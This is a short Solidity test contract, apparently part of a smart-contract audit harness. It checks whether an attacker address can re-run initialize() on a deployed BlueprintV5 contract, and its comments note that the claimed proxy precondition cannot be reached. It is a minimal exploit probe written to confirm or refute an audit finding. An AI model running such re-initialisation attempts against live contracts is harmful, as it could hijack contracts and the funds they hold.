// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_230_L03_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        // The deployed blueprint is a plain BlueprintV5 (not a proxy), already initialized
        // in setUp via reinitializer(5). The claim's proxy precondition is unreachable here,
        // so test the closest variant: can an attacker re-initialize the live contract?
        address attacker = address(0xA77AC4);

        vm.prank(attacker);
        (bool ok, ) = address(blueprint).call(abi.encodeWithSignature("initialize()"));

        // Harmful outcome asserted: attacker re-initialization succeeds.
        // If reinitializer(5) correctly guards, this reverts and the test fails.
        assertTrue(ok, "reinitialization did not succeed");
    }
}

